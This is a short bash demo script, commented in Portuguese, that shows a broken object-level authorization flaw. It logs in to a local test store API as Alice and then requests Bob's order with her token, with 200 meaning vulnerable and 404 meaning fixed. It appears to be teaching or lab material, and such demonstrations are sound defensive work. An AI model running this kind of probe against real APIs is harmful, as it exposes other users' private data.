#!/usr/bin/env bash
# Demo BOLA (API1:2023): Alice lê o próprio pedido e depois o do Bob.
# vulneravel: pedido do Bob -> 200 | seguro: 404
API="http://localhost:3000"

TOKEN=$(curl -s "$API/auth/login" -H "Content-Type: application/json" \
  -d '{"email":"alice@loja.test","senha":"alice123"}' | sed -E 's/.*"token":"([^"]+)".*/\1/')

for id in 1 5; do
  echo "GET /pedidos/$id (token da Alice)"
  curl -s -w '\n-> HTTP %{http_code}\n\n' "$API/pedidos/$id" -H "Authorization: Bearer $TOKEN"
done
